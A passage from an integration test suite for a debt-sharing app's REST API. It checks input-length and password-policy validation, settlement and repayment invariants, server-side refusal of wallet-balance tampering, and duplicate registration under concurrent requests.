        expect(goodOnlUpd.body.user.age).toBe(42);
      });

      test('WAY 4: Sub-Account Creditor <---> Online Debtor Inverted Field Rules', async () => {
        const w4OnlUser = {
          username: `w4_onl_v_${valTs.toString().slice(-6)}`,
          email: `w4_onl_v_${valTs}@fairshare-test.org`,
          password: 'Valid#W4Pass2026!',
          name: 'Online Debtor Valid',
          age: 30,
          phone: '+96170666777',
        };
        const regOnl4 = await request(server).post('/api/auth/register-init').send(w4OnlUser);
        expect([200, 201]).toContain(regOnl4.status);

        // Attempt invalid phone update on Online Debtor
        const badPhoneUpd = await request(server).post('/api/auth/update-profile').send({
          userId: regOnl4.body.user.id,
          username: w4OnlUser.username,
          phone: '+123456789012345678901', // > 20 chars
        });
        expect(badPhoneUpd.status).toBe(400);

        // Valid phone update
        const goodPhoneUpd = await request(server).post('/api/auth/update-profile').send({
          userId: regOnl4.body.user.id,
          username: w4OnlUser.username,
          phone: '+96171999888',
        });
        expect(goodPhoneUpd.status).toBe(200);
        expect(goodPhoneUpd.body.user.phone).toBe('+96171999888');
      });

      test('Field limits enforced on Forgot-Password, Password Change, and Email Change for Both Account Types', async () => {
        // 1. Forgot password: reject invalid email length (< 6 or > 128)
        const badForgotShort = await request(server).post('/api/auth/send-reset-otp').send({ email: 'a@b.' });
        expect(badForgotShort.status).toBe(400);

        const badForgotLong = await request(server).post('/api/auth/send-reset-otp').send({ email: 'a'.repeat(125) + '@test.org' });
        expect(badForgotLong.status).toBe(400);

        // 2. Change password on Online Account: reject password < 8 or > 64
        const badPassShort = await request(server).post('/api/auth/change-password').send({
          userId: testUserA.id,
          username: testUserA.username,
          oldPassword: testUserA.password,
          newPassword: 'short',
          confirmPassword: 'short',
        });
        expect(badPassShort.status).toBe(400);

        const badPassLong = await request(server).post('/api/auth/change-password').send({
          userId: testUserA.id,
          username: testUserA.username,
          oldPassword: testUserA.password,
          newPassword: 'LongP@ss1' + 'A'.repeat(60), // > 64 chars
          confirmPassword: 'LongP@ss1' + 'A'.repeat(60),
        });
        expect(badPassLong.status).toBe(400);

        // 3. Email change on Online Account: reject email < 6 or > 128 chars
        const badEmChangeShort = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: testUserA.id,
          newEmail: 'x@y',
        });
        expect(badEmChangeShort.status).toBe(400);

        const badEmChangeLong = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: testUserA.id,
          newEmail: 'e'.repeat(125) + '@domain.org',
        });
        expect(badEmChangeLong.status).toBe(400);

        // 4. Sub-Account (created from accounts list): verify field limits on change-password and email-change
        const subAccTest = {
          id: `acc_sub_limits_${valTs}`,
          name: 'Sub Account Limits',
          username: `sub_lim_${valTs.toString().slice(-6)}`,
          email: `sub_lim_${valTs}@fairshare-test.org`,
          passwordHash: 'Init#SubPass2026!',
          passwordHistory: ['Init#SubPass2026!'],
          mode: 'ONLINE',
        };
        await request(server).post('/api/sync/accounts').send({
          userId: `owner_${valTs}`,
          accounts: [subAccTest],
        });

        // 4a. Change Password on Sub-Account: reject < 8
        const subBadPass = await request(server).post('/api/auth/change-password').send({
          userId: subAccTest.id,
          username: subAccTest.username,
          oldPassword: 'Init#SubPass2026!',
          newPassword: '123',
          confirmPassword: '123',
        });
        expect(subBadPass.status).toBe(400);

        // 4b. Change Password on Sub-Account: reject > 64
        const subBadPassLong = await request(server).post('/api/auth/change-password').send({
          userId: subAccTest.id,
          username: subAccTest.username,
          oldPassword: 'Init#SubPass2026!',
          newPassword: 'Long#SubP@ss1' + 'X'.repeat(60), // > 64 chars
          confirmPassword: 'Long#SubP@ss1' + 'X'.repeat(60),
        });
        expect(subBadPassLong.status).toBe(400);

        // 4c. Change Password on Sub-Account: reject lacking 3 character classes
        const subBadClasses = await request(server).post('/api/auth/change-password').send({
          userId: subAccTest.id,
          username: subAccTest.username,
          oldPassword: 'Init#SubPass2026!',
          newPassword: 'onlylowercaseletters',
          confirmPassword: 'onlylowercaseletters',
        });
        expect(subBadClasses.status).toBe(400);

        // 4d. Change Password on Sub-Account: reject reusing last 3 passwords
        const subGoodPass1 = 'Sec0nd#SubPass2026!';
        const subChange1 = await request(server).post('/api/auth/change-password').send({
          userId: subAccTest.id,
          username: subAccTest.username,
          oldPassword: 'Init#SubPass2026!',
          newPassword: subGoodPass1,
          confirmPassword: subGoodPass1,
        });
        expect(subChange1.status).toBe(200);

        const subReuseOld = await request(server).post('/api/auth/change-password').send({
          userId: subAccTest.id,
          username: subAccTest.username,
          oldPassword: subGoodPass1,
          newPassword: 'Init#SubPass2026!', // was in history
          confirmPassword: 'Init#SubPass2026!',
        });
        expect(subReuseOld.status).toBe(400);

        // 5. Reset Password with OTP on Sub-Account: reject < 8, > 64, and history
        await request(server).post('/api/test/reset');
        const sendSubRst = await request(server).post('/api/auth/send-reset-otp').send({ email: subAccTest.email });
        expect(sendSubRst.status).toBe(200);
        let subRstCode = sendSubRst.body?.code;
        if (!subRstCode) {
          const g = await request(server).get(`/api/test/get-otp?email=${encodeURIComponent(subAccTest.email)}`);
          subRstCode = g.body?.otp;
        }

        const subRstShort = await request(server).post('/api/auth/reset-password-with-otp').send({
          email: subAccTest.email,
          userId: subAccTest.id,
          otp: subRstCode,
          newPassword: 'short',
          confirmPassword: 'short',
        });
        expect(subRstShort.status).toBe(400);

        const subRstLong = await request(server).post('/api/auth/reset-password-with-otp').send({
          email: subAccTest.email,
          userId: subAccTest.id,
          otp: subRstCode,
          newPassword: 'SubRst#P@ss1' + 'Y'.repeat(60), // > 64 chars
          confirmPassword: 'SubRst#P@ss1' + 'Y'.repeat(60),
        });
        expect(subRstLong.status).toBe(400);

        const subRstReuse = await request(server).post('/api/auth/reset-password-with-otp').send({
          email: subAccTest.email,
          userId: subAccTest.id,
          otp: subRstCode,
          newPassword: subGoodPass1, // current password
          confirmPassword: subGoodPass1,
        });
        expect(subRstReuse.status).toBe(400);

        // 6. Email Change on Sub-Account: reject < 6, > 128, and disposable email
        const subBadEmChange = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subAccTest.id,
          newEmail: 'bad@',
        });
        expect(subBadEmChange.status).toBe(400);

        const subDispEmChange = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subAccTest.id,
          newEmail: 'fake@mailinator.com',
        });
        expect(subDispEmChange.status).toBe(400);

        // 7. Profile Update on Sub-Account: reject Name < 2 or > 50, Age < 8 or > 100, Phone < 7 or > 15 digits
        const subBadName1 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          name: 'A', // 1 char
        });
        expect(subBadName1.status).toBe(400);

        const subBadName2 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          name: 'B'.repeat(51), // 51 chars
        });
        expect(subBadName2.status).toBe(400);

        const subBadAge1 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          age: 7, // < 8
        });
        expect(subBadAge1.status).toBe(400);

        const subBadAge2 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          age: 101, // > 100
        });
        expect(subBadAge2.status).toBe(400);

        const subBadPhone1 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          phone: '123456', // 6 digits (< 7)
        });
        expect(subBadPhone1.status).toBe(400);

        const subBadPhone2 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          phone: '1234567890123456', // 16 digits (> 15)
        });
        expect(subBadPhone2.status).toBe(400);

        const subBadPhone3 = await request(server).post('/api/auth/update-profile').send({
          userId: subAccTest.id,
          phone: '+123456789012345678901', // > 20 chars
        });
        expect(subBadPhone3.status).toBe(400);
      });
    });

    describe('21. The 5 New Core Invariants Across The 4 Ways Matrix (فحوصات تجريبية شاملة)', () => {
      let invTs = Date.now();
      let regAUser: any;
      let regBUser: any;
      let subAAcc: UserAccount;
      let subBAcc: UserAccount;
      let regAId: string;
      let regBId: string;
      let waysList: Array<{ name: string; cred: string; deb: string; credUserId: string; debUserId: string }>;

      beforeEach(async () => {
        invTs = Date.now() + Math.floor(Math.random() * 1000000);
        const invSfx = `${invTs.toString().slice(-6)}_${Math.random().toString(36).slice(2, 5)}`;
        // Register Online A
        regAUser = {
          username: `u_inv_ra_${invSfx}`,
          email: `u_inv_ra_${invTs}_${invSfx}@fairshare-test.org`,
          password: 'Pass#Secure2026!RegA',
          name: 'Unit Reg User A',
        };
        const regARes = await request(server).post('/api/auth/register-init').send(regAUser);
        expect([200, 201]).toContain(regARes.status);
        regAId = regARes.body?.user?.id || regAUser.username;
        await verifyTestUserOtp(regAUser.email, regAId);

        // Register Online B
        regBUser = {
          username: `u_inv_rb_${invSfx}`,
          email: `u_inv_rb_${invTs}_${invSfx}@fairshare-test.org`,
          password: 'Pass#Secure2026!RegB',
          name: 'Unit Reg User B',
        };
        const regBRes = await request(server).post('/api/auth/register-init').send(regBUser);
        expect([200, 201]).toContain(regBRes.status);
        regBId = regBRes.body?.user?.id || regBUser.username;
        await verifyTestUserOtp(regBUser.email, regBId);

        // Sub Accounts A and B under Owner
        const ownerId = `owner_inv_${invTs}`;
        subAAcc = {
          id: `acc_unit_sa_${invTs}`,
          name: 'Unit Sub User A',
          username: `u_inv_sa_${invSfx}`,
          email: `u_inv_sa_${invTs}_${invSfx}@fairshare-test.org`,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
          emailVerified: true,
        };
        subBAcc = {
          id: `acc_unit_sb_${invTs}`,
          name: 'Unit Sub User B',
          username: `u_inv_sb_${invSfx}`,
          email: `u_inv_sb_${invTs}_${invSfx}@fairshare-test.org`,
          avatarColor: 'from-teal-500 to-cyan-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
          emailVerified: true,
        };
        const syncSubRes = await request(server).post('/api/sync/accounts').send({
          userId: ownerId,
          accounts: [subAAcc, subBAcc],
        });
        expect(syncSubRes.status).toBe(200);
        if (Array.isArray(syncSubRes.body?.accounts)) {
          const saMatch = syncSubRes.body.accounts.find((a: any) => a?.username === subAAcc.username);
          const sbMatch = syncSubRes.body.accounts.find((a: any) => a?.username === subBAcc.username);
          if (saMatch?.id) subAAcc.id = saMatch.id;
          if (sbMatch?.id) subBAcc.id = sbMatch.id;
        }
        await verifyTestUserOtp(subAAcc.email, subAAcc.id);
        await verifyTestUserOtp(subBAcc.email, subBAcc.id);

        waysList = [
          { name: 'WAY 1 (Online <-> Online)', cred: regAUser.username, deb: regBUser.username, credUserId: regAId, debUserId: regBId },
          { name: 'WAY 2 (Sub <-> Sub)', cred: subAAcc.username, deb: subBAcc.username, credUserId: subAAcc.id, debUserId: subBAcc.id },
          { name: 'WAY 3 (Online <-> Sub)', cred: regAUser.username, deb: subAAcc.username, credUserId: regAId, debUserId: subAAcc.id },
          { name: 'WAY 4 (Sub <-> Online)', cred: subAAcc.username, deb: regAUser.username, credUserId: subAAcc.id, debUserId: regAId },
        ];

        // Establish real mutual friendships across all 4 matrix pairs and fund creditor/debtor wallets
        for (const [u1, id1, u2, id2] of [
          [regAUser.username, regAId, regBUser.username, regBId],
          [subAAcc.username, subAAcc.id, subBAcc.username, subBAcc.id],
          [regAUser.username, regAId, subAAcc.username, subAAcc.id],
        ] as Array<[string, string, string, string]>) {
          const frA = await request(server).post('/api/friends/send-request').send({ senderUserId: id1, senderUsername: u1, targetUsername: u2 });
          expect(frA.status).toBe(200);
          expect(frA.body.fakeSuccess).not.toBe(true);
          const frB = await request(server).post('/api/friends/send-request').send({ senderUserId: id2, senderUsername: u2, targetUsername: u1 });
          expect(frB.status).toBe(200);
          expect(frB.body.autoAccepted).toBe(true);
        }
        for (const uid of [regAId, regBId, subAAcc.id, subBAcc.id]) {
          await request(server).post('/api/test/seed-wallet-cash').send({
            userId: uid, accountId: uid, mode: 'ONLINE', walletCash: 5000, currency: 'USD',
          });
          await request(server).post('/api/sync/backup').send({
            userId: uid, accountId: uid, mode: 'ONLINE', walletCash: 5000, walletCurrency: 'USD', contacts: [], transactions: [],
          });
        }
      });

      test('Invariant 1: Single Settlement Endpoint Shield across 4 Ways (/api/ledger/settle & /api/transactions/settle)', async () => {
        for (let i = 0; i < waysList.length; i++) {
          const w = waysList[i];
          const endpoint = i % 2 === 0 ? '/api/ledger/settle' : '/api/transactions/settle';
          const wayIp = `198.51.100.${90 + i}`;

          // 1. Empty transactionId rejection (HTTP 400)
          const emptyRes = await request(server).post(endpoint).set('x-forwarded-for', wayIp).send({
            transactionId: '',
            payerUsername: w.deb,
            recipientUsername: w.cred,
          });
          expect(emptyRes.status).toBe(400);
          expect(emptyRes.body.success).toBe(false);

          // 2. Non-existent / fake transactionId rejection (HTTP 404)
          const fakeRes = await request(server).post(endpoint).set('x-forwarded-for', wayIp).send({
            transactionId: `tx_fake_jest_${invTs}_w${i}`,
            payerUsername: w.deb,
            recipientUsername: w.cred,
          });
          expect(fakeRes.status).toBe(404);
          expect(fakeRes.body.success).toBe(false);

          // 3. Create as PENDING_APPROVAL then CONFIRM via respond-online before settling
          const txId = `tx_unit_c1_w${i}_${invTs}`;
          const crRes = await request(server).post('/api/transactions/create-online').set('x-forwarded-for', wayIp).send({
            senderUserId: w.credUserId,
            senderUsername: w.cred,
            targetUsername: w.deb,
            transaction: {
              id: txId,
              signedAmount: -200,
              originalAmount: 200,
              originalCurrency: 'USD',
              flowType: 'YOU_PAID_THEM',
              mode: 'ONLINE',
              status: 'PENDING_APPROVAL',
            },
          });
          expect(crRes.status).toBe(200);

          const confRes = await request(server).post('/api/transactions/respond-online').set('x-forwarded-for', wayIp).send({
            transactionId: txId,
            senderUsername: w.cred,
            responderUsername: w.deb,
            actionType: 'CONFIRM',
          });
          expect(confRes.status).toBe(200);
          expect(confRes.body.finalStatus).toBe('CONFIRMED');

          const settleRes = await request(server).post(endpoint).set('x-forwarded-for', wayIp).send({
            transactionId: txId,
            payerUsername: w.deb,
            recipientUsername: w.cred,
            amount: 200,
            currency: 'USD',
          });
          expect(settleRes.status).toBe(200);
          expect(settleRes.body.settled).toBe(true);

          // 4. Resettle already settled transaction (HTTP 409 Conflict)
          const resettleRes = await request(server).post(endpoint).set('x-forwarded-for', wayIp).send({
            transactionId: txId,
            payerUsername: w.deb,
            recipientUsername: w.cred,
            amount: 200,
            currency: 'USD',
          });
          expect(resettleRes.status).toBe(409);
          expect(resettleRes.body.conflict).toBe(true);
        }
      });

      test('Invariant 2: Non-Positive Partial Repayment Shield across 4 Ways (/api/transactions/partial-repayment)', async () => {
        for (let i = 0; i < waysList.length; i++) {
          const w = waysList[i];
          const txId = `tx_unit_c2_w${i}_${invTs}`;
          const crRes = await request(server).post('/api/transactions/create-online').send({
            senderUserId: w.credUserId,
            senderUsername: w.cred,
            targetUsername: w.deb,
            transaction: {
              id: txId,
              signedAmount: -300,
              originalAmount: 300,
              originalCurrency: 'USD',
              flowType: 'YOU_PAID_THEM',
              mode: 'ONLINE',
              status: 'PENDING_APPROVAL',
            },
          });
          expect(crRes.status).toBe(200);

          const confRes = await request(server).post('/api/transactions/respond-online').send({
            transactionId: txId,
            senderUsername: w.cred,
            responderUsername: w.deb,
            actionType: 'CONFIRM',
          });
          expect(confRes.status).toBe(200);

          // 1. Negative amount (-50) -> 400
          const negRes = await request(server).post('/api/transactions/partial-repayment').send({
            debtTransactionId: txId,
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: -50,
            currency: 'USD',
          });
          expect(negRes.status).toBe(400);
          expect(negRes.body.error).toContain('موجباً');

          // 2. Zero amount (0) -> 400
          const zeroRes = await request(server).post('/api/transactions/partial-repayment').send({
            debtTransactionId: txId,
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: 0,
            currency: 'USD',
          });
          expect(zeroRes.status).toBe(400);
          expect(zeroRes.body.error).toContain('موجباً');

          // 3. Non-numeric amount ("abc") -> 400
          const nanRes = await request(server).post('/api/transactions/partial-repayment').send({
            debtTransactionId: txId,
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: 'abc',
            currency: 'USD',
          });
          expect(nanRes.status).toBe(400);
          expect(nanRes.body.error).toContain('موجباً');
        }
      });

      test('Invariant 3: Direct Cashflow Extension Rejection Shield across 4 Ways (/api/transactions/extend-debt)', async () => {
        for (let i = 0; i < waysList.length; i++) {
          const w = waysList[i];
          const cashflowTxId = `tx_unit_c3_w${i}_${invTs}`;
          // Store a real direct cashflow entry in the account ledger (preserving existing transactions)
          const prevRes = await request(server).post('/api/sync/restore').send({
            userId: w.debUserId, accountId: w.debUserId, mode: 'ONLINE',
          });
          const prevTxs = Array.isArray(prevRes.body?.transactions) ? prevRes.body.transactions : [];
          const prevContacts = Array.isArray(prevRes.body?.contacts) ? prevRes.body.contacts : [];
          const directCfTx = {
            id: cashflowTxId,
            contactId: 'c-cash-1',
            contactName: 'Direct Expense',
            signedAmount: -150,
            originalAmount: 150,
            originalCurrency: 'USD',
            flowType: 'EXPENSE',
            isDirectCashflow: true,
            settled: true,
            status: 'CONFIRMED',
            category: 'General',
            date: new Date().toISOString(),
            mode: 'ONLINE',
          };
          const bkRes = await request(server).post('/api/sync/backup').send({
            userId: w.debUserId,
            accountId: w.debUserId,
            mode: 'ONLINE',
            walletCash: typeof prevRes.body?.walletCash === 'number' ? prevRes.body.walletCash : 5000,
            walletCurrency: 'USD',
            contacts: prevContacts,
            transactions: [...prevTxs, directCfTx],
          });
          expect(bkRes.status).toBe(200);

          const extRes = await request(server).post('/api/transactions/extend-debt').send({
            transactionId: cashflowTxId,
            requestedBy: w.deb,
            newDueDate: new Date(Date.now() + 86400000 * 10).toISOString(),
            actionType: 'REQUEST',
            reason: 'Attempting invalid direct cashflow extension',
          });
          expect(extRes.status).toBe(400);
          expect(extRes.body.error).toBe('لا يمكن تمديد مهلة مصروف شخصي أو دخل نقدي مباشر');
        }
      });

      test('Invariant 4: Non-Existent Pending Extension Guard across 4 Ways (/api/transactions/extend-debt)', async () => {
        for (let i = 0; i < waysList.length; i++) {
          const w = waysList[i];
          const noExtTxId = `tx_unit_c4_w${i}_${invTs}`;
          const crRes = await request(server).post('/api/transactions/create-online').send({
            senderUserId: w.credUserId,
            senderUsername: w.cred,
            targetUsername: w.deb,
            transaction: {
              id: noExtTxId,
              signedAmount: -220,
              originalAmount: 220,
              originalCurrency: 'USD',
              flowType: 'YOU_PAID_THEM',
              mode: 'ONLINE',
              status: 'PENDING_APPROVAL',
            },
          });
          expect(crRes.status).toBe(200);

          const confRes = await request(server).post('/api/transactions/respond-online').send({
            transactionId: noExtTxId,
            senderUsername: w.cred,
            responderUsername: w.deb,
            actionType: 'CONFIRM',
          });
          expect(confRes.status).toBe(200);

          // ACCEPT on non-existent pending extension
          const accRes = await request(server).post('/api/transactions/extend-debt').send({
            transactionId: noExtTxId,
            requestedBy: w.cred,
            actionType: 'ACCEPT',
          });
          expect(accRes.status).toBe(400);
          expect(accRes.body.error).toBe('لا يوجد طلب تمديد معلق لهذه المعاملة لاتخاذ قرار بشأنه');

          // REJECT on non-existent pending extension
          const rejRes = await request(server).post('/api/transactions/extend-debt').send({
            transactionId: noExtTxId,
            requestedBy: w.cred,
            actionType: 'REJECT',
          });
          expect(rejRes.status).toBe(400);
          expect(rejRes.body.error).toBe('لا يوجد طلب تمديد معلق لهذه المعاملة لاتخاذ قرار بشأنه');
        }
      });

      test('Invariant 5: Wallet Cash Fast Sync Shield across 4 Ways (/api/sync/wallet-cash)', async () => {
        for (let i = 0; i < waysList.length; i++) {
          const w = waysList[i];

          // 1. Invalid / non-numeric walletCash -> 400
          const badRes = await request(server).post('/api/sync/wallet-cash').send({
            userId: w.credUserId,
            walletCash: 'invalid_cash',
          });
          expect(badRes.status).toBe(400);
          expect(['معرف المستخدم والرصيد مطلوبان', 'رصيد غير سالب صالح مطلوب']).toContain(badRes.body.error);

          // 2. Seed known USD balances and verify direct client walletCash tampering is blocked with 403
          await request(server).post('/api/test/seed-wallet-cash').send({
            userId: w.credUserId,
            accountId: w.credUserId,
            walletCash: 100,
            currency: 'USD',
            walletCurrency: 'USD',
            mode: 'ONLINE',
          });
          const tamperCredRes = await request(server).post('/api/sync/wallet-cash').send({
            userId: w.credUserId,
            accountId: w.credUserId,
            walletCash: 1600.75,
            currency: 'USD',
          });
          expect(tamperCredRes.status).toBe(403);
          expect(tamperCredRes.body.success).toBe(false);
          expect(tamperCredRes.body.walletCashServerAuthoritative).toBe(true);
          expect(tamperCredRes.body.walletCash).toBe(100);

          await request(server).post('/api/test/seed-wallet-cash').send({
            userId: w.debUserId,
            accountId: w.debUserId,
            walletCash: 75,
            currency: 'USD',
            walletCurrency: 'USD',
            mode: 'ONLINE',
          });
          const tamperDebRes = await request(server).post('/api/sync/wallet-cash').send({
            userId: w.debUserId,
            accountId: w.debUserId,
            walletCash: 750.25,
            currency: 'USD',
          });
          expect(tamperDebRes.status).toBe(403);
          expect(tamperDebRes.body.success).toBe(false);
          expect(tamperDebRes.body.walletCashServerAuthoritative).toBe(true);
          expect(tamperDebRes.body.walletCash).toBe(75);

          // 3. Server-authoritative currency preference & conversion sync succeeds when not forging cash
          const switchEurRes = await request(server).post('/api/sync/wallet-cash').send({
            userId: w.credUserId,
            accountId: w.credUserId,
            currency: 'EUR',
            walletCurrency: 'EUR',
            mode: 'ONLINE',
          });
          expect(switchEurRes.status).toBe(200);
          expect(switchEurRes.body.success).toBe(true);
          expect(switchEurRes.body.walletCurrency).toBe('EUR');
          expect(switchEurRes.body.walletCash).toBeGreaterThan(0);
          expect(switchEurRes.body.walletCash).not.toBe(100);

          const switchUsdRes = await request(server).post('/api/sync/wallet-cash').send({
            userId: w.credUserId,
            accountId: w.credUserId,
            currency: 'USD',
            walletCurrency: 'USD',
            mode: 'ONLINE',
          });
          expect(switchUsdRes.status).toBe(200);
          expect(switchUsdRes.body.walletCurrency).toBe('USD');
          expect(switchUsdRes.body.walletCash).toBeCloseTo(100, 1);
        }
      });
    });

    describe('22. The Extended Core Invariants Across The 4 Ways Matrix (فحوصات تجريبية شاملة)', () => {
      const extTs = Date.now();
      let regAUser: any;
      let regBUser: any;
      let subAAcc: UserAccount;
      let subBAcc: UserAccount;
      let regAId: string;
      let regBId: string;
      let waysList: Array<{ name: string; cred: string; deb: string; credUserId: string; debUserId: string }>;

      beforeAll(async () => {
        // Register Online A
        regAUser = {
          username: `u_ext_ra_${extTs.toString().slice(-6)}`,
          email: `u_ext_ra_${extTs}@fairshare-test.org`,
          password: 'Pass#Secure2026!ExtA',
          name: 'Unit Ext User A',
        };
        const regARes = await request(server).post('/api/auth/register-init').send(regAUser);
        regAId = regARes.body?.user?.id || regAUser.username;
        await verifyTestUserOtp(regAUser.email, regAId);

        // Register Online B
        regBUser = {
          username: `u_ext_rb_${extTs.toString().slice(-6)}`,
          email: `u_ext_rb_${extTs}@fairshare-test.org`,
          password: 'Pass#Secure2026!ExtB',
          name: 'Unit Ext User B',
        };
        const regBRes = await request(server).post('/api/auth/register-init').send(regBUser);
        regBId = regBRes.body?.user?.id || regBUser.username;
        await verifyTestUserOtp(regBUser.email, regBId);

        // Sub Accounts A and B under Owner
        const ownerId = `owner_ext_${extTs}`;
        subAAcc = {
          id: `acc_unit_ext_sa_${extTs}`,
          name: 'Unit Ext Sub User A',
          username: `u_ext_sa_${extTs.toString().slice(-6)}`,
          email: `u_ext_sa_${extTs}@fairshare-test.org`,
          avatarColor: 'from-emerald-500 to-teal-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
          emailVerified: true,
        };
        subBAcc = {
          id: `acc_unit_ext_sb_${extTs}`,
          name: 'Unit Ext Sub User B',
          username: `u_ext_sb_${extTs.toString().slice(-6)}`,
          email: `u_ext_sb_${extTs}@fairshare-test.org`,
          avatarColor: 'from-teal-500 to-cyan-600',
          createdAt: new Date().toISOString(),
          mode: 'ONLINE',
          emailVerified: true,
        };
        const syncExtSubRes = await request(server).post('/api/sync/accounts').send({
          userId: ownerId,
          accounts: [subAAcc, subBAcc],
        });
        expect(syncExtSubRes.status).toBe(200);
        if (Array.isArray(syncExtSubRes.body?.accounts)) {
          const saMatch = syncExtSubRes.body.accounts.find((a: any) => a?.username === subAAcc.username);
          const sbMatch = syncExtSubRes.body.accounts.find((a: any) => a?.username === subBAcc.username);
          if (saMatch?.id) subAAcc.id = saMatch.id;
          if (sbMatch?.id) subBAcc.id = sbMatch.id;
        }
        await verifyTestUserOtp(subAAcc.email, subAAcc.id);
        await verifyTestUserOtp(subBAcc.email, subBAcc.id);

        waysList = [
          { name: 'WAY 1 (Online <-> Online)', cred: regAUser.username, deb: regBUser.username, credUserId: regAId, debUserId: regBId },
          { name: 'WAY 2 (Sub <-> Sub)', cred: subAAcc.username, deb: subBAcc.username, credUserId: subAAcc.id, debUserId: subBAcc.id },
          { name: 'WAY 3 (Online <-> Sub)', cred: regAUser.username, deb: subAAcc.username, credUserId: regAId, debUserId: subAAcc.id },
          { name: 'WAY 4 (Sub <-> Online)', cred: subAAcc.username, deb: regAUser.username, credUserId: subAAcc.id, debUserId: regAId },
        ];

        for (const [u1, id1, u2, id2] of [
          [regAUser.username, regAId, regBUser.username, regBId],
          [subAAcc.username, subAAcc.id, subBAcc.username, subBAcc.id],
          [regAUser.username, regAId, subAAcc.username, subAAcc.id],
        ] as Array<[string, string, string, string]>) {
          await ensureFriends({ id: id1, username: u1 }, { id: id2, username: u2 });
        }
        for (const uid of [regAId, regBId, subAAcc.id, subBAcc.id]) {
          await request(server).post('/api/test/seed-wallet-cash').send({
            userId: uid,
            accountId: uid,
            mode: 'ONLINE',
            walletCash: 5000,
            currency: 'USD',
          });
        }
      });

      test('Invariant 1: FIFO Multi-Debt Settlement across 4 Ways (/api/transactions/settle-multi-debt)', async () => {
        for (let i = 0; i < waysList.length; i++) {
          const w = waysList[i];
          const wayIp = `198.51.100.${110 + i}`;

          // 1. Non-positive paymentAmount rejection (-50, 0, "abc")
          const negRes = await request(server).post('/api/transactions/settle-multi-debt').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: -50,
          });
          expect(negRes.status).toBe(400);
          expect(negRes.body.error).toContain('موجباً');

          const zeroRes = await request(server).post('/api/transactions/settle-multi-debt').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: 0,
          });
          expect(zeroRes.status).toBe(400);
          expect(zeroRes.body.error).toContain('موجباً');

          const nanRes = await request(server).post('/api/transactions/settle-multi-debt').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: 'abc',
          });
          expect(nanRes.status).toBe(400);
          expect(nanRes.body.error).toContain('موجباً');

          // 2. Create 2 sequential debt transactions (older: $100, newer: $50)
          const oldDebtId = `tx_fifo_old_w${i}_${extTs}`;
          const newDebtId = `tx_fifo_new_w${i}_${extTs}`;

          const crOld = await request(server).post('/api/transactions/create-online').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            senderUsername: w.cred,
            targetUsername: w.deb,
            transaction: {
              id: oldDebtId,
              signedAmount: -100,
              originalAmount: 100,
              originalCurrency: 'USD',
              date: new Date(Date.now() - 3600000).toISOString(),
              status: 'PENDING_APPROVAL',
            },
          });
          expect(crOld.status).toBe(200);
          const confOld = await request(server).post('/api/transactions/respond-online').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            responderUsername: w.deb,
            senderUsername: w.cred,
            transactionId: oldDebtId,
            actionType: 'CONFIRM',
          });
          expect(confOld.status).toBe(200);

          const crNew = await request(server).post('/api/transactions/create-online').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            senderUsername: w.cred,
            targetUsername: w.deb,
            transaction: {
              id: newDebtId,
              signedAmount: -50,
              originalAmount: 50,
              originalCurrency: 'USD',
              date: new Date().toISOString(),
              status: 'PENDING_APPROVAL',
            },
          });
          expect(crNew.status).toBe(200);
          const confNew = await request(server).post('/api/transactions/respond-online').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            responderUsername: w.deb,
            senderUsername: w.cred,
            transactionId: newDebtId,
            actionType: 'CONFIRM',
          });
          expect(confNew.status).toBe(200);

          // 3. Settle multi-debt with lump sum 120$ -> old (100) settled: true, new (50) remaining: 30
          const multiRes = await request(server).post('/api/transactions/settle-multi-debt').set('x-bypass-cooldown', 'true').set('x-forwarded-for', wayIp).send({
            payerUsername: w.deb,
            recipientUsername: w.cred,
            paymentAmount: 120,
            currency: 'USD',
            debtTransactionIds: [oldDebtId, newDebtId],
          });
          expect(multiRes.status).toBe(200);
          expect(multiRes.body.success).toBe(true);
          expect(multiRes.body.settledTxIds).toContain(oldDebtId);
          expect(multiRes.body.partiallySettledTxIds).toContain(newDebtId);
          expect(multiRes.body.totalApplied).toBe(120);
        }
      });

      test('Invariant 2: Simultaneous Registration Race Guard across 4 Ways (Promise.all duplicate prevention)', async () => {
        const raceWays = [
          { name: 'WAY 1 (Online <-> Online)', prefix: 'race_w1' },
          { name: 'WAY 2 (Sub <-> Sub)', prefix: 'race_w2' },
          { name: 'WAY 3 (Online <-> Sub)', prefix: 'race_w3' },
          { name: 'WAY 4 (Sub <-> Online Inverted)', prefix: 'race_w4' },
        ];

        for (let i = 0; i < raceWays.length; i++) {
          const rw = raceWays[i];
          const raceUser = `${rw.prefix}_${extTs.toString().slice(-5)}_${i}`;
          const raceEmail = `${rw.prefix}_${extTs}_${i}@fairshare-test.org`;

          // Send two simultaneous register-init requests in the exact same millisecond
          const [reg1, reg2] = await Promise.all([
            request(server).post('/api/auth/register-init').send({
              username: raceUser,
              email: raceEmail,
              password: 'Pass#RaceSecure2026!',
